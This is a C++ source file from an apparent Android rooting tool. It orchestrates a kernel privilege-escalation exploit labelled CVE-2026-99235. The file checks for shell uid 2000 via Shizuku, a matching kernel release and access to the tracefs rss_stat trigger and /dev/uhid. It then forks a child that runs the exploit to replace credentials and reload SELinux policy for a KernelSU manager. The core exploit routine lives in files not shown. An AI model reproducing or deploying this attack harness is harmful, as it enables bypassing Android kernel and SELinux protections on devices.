#include "session/backend/cve_2026_99235_backend.hpp"

#include "session/backend/cve_2026_99235/exploit.hpp"
#include "session/backend/cve_2026_99235/target.hpp"
#include "support/logging.h"
#include "support/run_state.hpp"

#include <cerrno>
#include <cstdio>
#include <cstdlib>
#include <cstring>
#include <string>
#include <string_view>
#include <sys/utsname.h>
#include <sys/wait.h>
#include <unistd.h>

namespace lsprivilege::session::backend {
    namespace {
        constexpr const char *kKmi = "android17-6.18";
        constexpr const char *kRssStatTrigger =
                "/sys/kernel/tracing/events/kmem/rss_stat/trigger";

        [[nodiscard]] StageResult clean_skip(const char *message) {
            pr_warning("cve_2026_99235: %s\n", message);
            support::run_state::complete("preflight");
            return StageResult::CleanSkip;
        }
    } // namespace

    template <class Middleware>
        requires route::NoMiddleware<Middleware>
    StageResult Cve2026_99235Policy::run(ExploitSession &session,
                                         const profile::kernel_offsets &decoded,
                                         const char *debug_dir, bool force_attack,
                                         VictimChain &chain) {
        (void) debug_dir;
        (void) force_attack;
        (void) chain;

        support::run_state::enter("preflight");

        /* The tracefs/uhid surfaces this exploit needs are reachable from the
         * shell domain only. The app path is intentionally unsupported; the
         * profile recommends Shizuku so the normal UI flow runs as uid 2000. */
        if (::getuid() != 2000) {
            return clean_skip("requires shell uid 2000 (enable Shizuku)");
        }

        const std::string_view profile_release =
                decoded.uname_r != nullptr ? std::string_view(decoded.uname_r) : std::string_view{};
        if (profile_release.empty()) {
            return clean_skip("profile kernel release missing");
        }
        struct utsname uts{};
        if (::uname(&uts) != 0) {
            return clean_skip("uname failed");
        }
        if (std::string_view(uts.release) != profile_release) {
            pr_warning("cve_2026_99235: running kernel %s does not match profile release %s\n",
                       uts.release, std::string(profile_release).c_str());
            return clean_skip("profile kernel release mismatch");
        }
        const cve99235::Target *target = cve99235::find_target(profile_release);
        if (target == nullptr) {
            return clean_skip("no native target profile for this kernel release");
        }
        if (::access(kRssStatTrigger, W_OK) != 0 || ::access("/dev/uhid", R_OK | W_OK) != 0) {
            return clean_skip("tracefs or /dev/uhid is not accessible");
        }

        const char *ksud_env = ::getenv("LSPRIVILEGE_KSUD");
        const std::string ksud_override = ksud_env != nullptr ? ksud_env : "";
        std::string manager_package;
        std::string resolve_error;
        const std::string ksud_path =
                cve99235::resolve_ksud(ksud_override, manager_package, resolve_error);
        if (ksud_path.empty()) {
            pr_warning("cve_2026_99235: manager resolution failed: %s\n",
                       resolve_error.c_str());
            return clean_skip("KernelSU-compatible libksud.so manager missing");
        }
        (void) session;

        support::run_state::complete("preflight");
        support::run_state::enter("exploit");

        /* Keep the parent process (and run_state channel) untouched by the
         * credential replacement and late-load SELinux policy reload. The
         * exploit itself is native C++ linked into liblsprivilege.so; only a
         * forked child executes it, never an external helper binary. */
        const pid_t child = ::fork();
        if (child < 0) {
            pr_warning("cve_2026_99235: fork failed: %s\n", std::strerror(errno));
            return StageResult::Failed;
        }
        if (child == 0) {
            const int code = cve99235::run_exploit(*target, ksud_path,
                                                   manager_package, kKmi);
            ::_exit(code);
        }

        int status = 0;
        while (::waitpid(child, &status, 0) < 0) {
            if (errno != EINTR) {
                pr_warning("cve_2026_99235: waitpid failed: %s\n", std::strerror(errno));
                return StageResult::Failed;
            }
        }

        if (WIFEXITED(status)) {
            const int code = WEXITSTATUS(status);
            if (code == 0) {
                support::run_state::complete("exploit");
                support::run_state::enter("handoff");
                support::run_state::complete("handoff");
                return StageResult::Done;
            }
            pr_warning("cve_2026_99235: exploit child exited code=%d\n", code);
            /* 1 usage / 2 preflight/leak/read / 70 manager resolution /
             * 127 exec failure: no kernel write happened, safe to advance. */
            if (code == 1 || code == 2 || code == 70 || code == 127) {
                return StageResult::CleanSkip;
            }
            return StageResult::Failed;
        }
        if (WIFSIGNALED(status)) {
            pr_warning("cve_2026_99235: exploit child killed by signal=%d\n",
                       WTERMSIG(status));
        }
        return StageResult::Failed;
    }

    template StageResult Cve2026_99235Policy::run<route::NoMiddlewarePolicy>(
            ExploitSession &, const profile::kernel_offsets &, const char *,
            bool, VictimChain &);
} // namespace lsprivilege::session::backend
